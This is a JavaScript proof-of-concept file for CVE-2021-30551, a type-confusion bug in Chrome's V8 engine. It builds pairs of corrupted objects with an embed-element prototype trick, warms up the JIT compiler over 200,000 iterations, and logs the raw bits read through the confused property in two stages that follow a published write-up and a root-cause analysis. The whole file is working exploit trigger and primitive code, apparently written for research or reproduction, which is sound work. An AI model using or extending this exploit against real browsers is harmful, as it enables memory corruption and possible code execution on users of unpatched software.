// CVE-2021-30551: try the write-up's stage-1 read after a 200000-iteration
// warm-up (TurboFan may not have optimised at 10k), plus the RCA read shape.
var print = (typeof print === 'function') ? print : function (m) { };
window.onerror = function (m) { print('S2 ERR ' + m); return false; };

var buf = new ArrayBuffer(8);
var f64a = new Float64Array(buf);
var u64a = new BigUint64Array(buf);
var u32a = new Uint32Array(buf);
function ftou(f) { f64a[0] = f; return u64a[0]; }
function high32u(u) { u64a[0] = u; return u32a[1]; }
function low32u(u) { u64a[0] = u; return u32a[0]; }
function hex(x) { return x.toString(16); }
function bitsOf(v) {
  try { var u = ftou(v); return hex(high32u(u)) + ':' + hex(low32u(u)); }
  catch (e) { return 'ERR ' + e.name; }
}

createCorruptedPair = (proto, value_1, value_2) => {
  setPropertyViaEmbed = (object, value, handler) => {
    const embed = document.createElement('embed');
    embed.onload = handler;
    embed.type = 'text/html';
    Object.setPrototypeOf(proto, embed);
    document.body.appendChild(embed);
    object.corrupted_prop = value;
    embed.remove();
  }
  const object_1 = { __proto__: proto };
  object_1.regular_prop = 1;
  setPropertyViaEmbed(object_1, value_2, () => {
    Object.setPrototypeOf(proto, null);
    object_1.corrupted_prop = value_1;
  });
  const object_2 = { __proto__: proto };
  object_2.regular_prop = 1;
  setPropertyViaEmbed(object_2, value_2, () => {
    Object.setPrototypeOf(proto, null);
    object_2.corrupted_prop = value_1;
    object_1.regular_prop = 1.1;
  });
  return [object_1, object_2];
}

double_arr = [1.1];
obj_arr = [double_arr, {}];

// --- stage A: write-up shape, big warm-up ---
protoA = {};
const [a1, a2] = createCorruptedPair(protoA, 1.1, obj_arr);
print('S2 A pair-built');
read_props_elems = (o) => { return o.corrupted_prop; };
for (let i = 0; i < 200000; ++i) read_props_elems(a1);
try {
  var va = read_props_elems(a2);
  print('S2 A read2 typeof=' + typeof va + ' isArr=' + Array.isArray(va) + ' bits=' + bitsOf(va));
  var va1 = read_props_elems(a1);
  print('S2 A read1 typeof=' + typeof va1 + ' isArr=' + Array.isArray(va1) + ' bits=' + bitsOf(va1));
} catch (e) { print('S2 A threw ' + e.name + ' ' + e.message); }
print('S2 A direct2 typeof=' + typeof a2.corrupted_prop + ' isArr=' + Array.isArray(a2.corrupted_prop));

// --- stage B: RCA shape, big warm-up ---
var array = [1.1]; array.prop = 1;
protoB = {};
const [b1, b2] = createCorruptedPair(protoB, array, 2261620.509803918);
jit = (object) => { return object.corrupted_prop[0]; };
try {
  for (var i = 0; i < 200000; ++i) jit(b1);
  var r = jit(b2);
  print('S2 B jit2 typeof=' + typeof r + ' bits=' + bitsOf(r) + ' num=' + Number(r));
} catch (e) { print('S2 B threw ' + e.name + ' ' + e.message); }
print('S2 done');
